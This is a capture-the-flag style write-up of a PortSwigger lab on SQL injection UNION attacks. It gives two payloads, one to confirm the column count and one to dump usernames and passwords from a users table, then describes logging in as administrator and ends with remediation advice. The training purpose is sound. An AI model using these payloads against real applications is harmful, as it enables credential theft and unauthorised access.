# Lab: SQL Injection UNION Attack, Retrieving Data from Other Tables

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [SQL injection UNION attack, retrieving data from other tables](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables)

## Overview

The category filter is vulnerable to SQL injection. The query returns 2 text columns. Using a UNION attack, the contents of the `users` table (username and password) are retrieved and the administrator's credentials are used to log in.

## Key Concepts

- **UNION data retrieval:** Once column count and types are known, any table the database user has access to can be queried.
- **Direct column mapping:** When both columns are text, username and password map directly to two columns without concatenation.

## Attack Flow

### Step 1 — Confirm 2 text columns

```
' UNION SELECT 'a','b'--
```
Both values appear in the response.

### Step 2 — Dump the users table

```
' UNION SELECT username,password FROM users--
```

The response includes all usernames and passwords.

### Step 3 — Log in as administrator

Use the retrieved password at `/login` — lab solved.

## Remediation

- Use parameterised queries.
- Apply least privilege — the app database user should not have SELECT access on `users`.
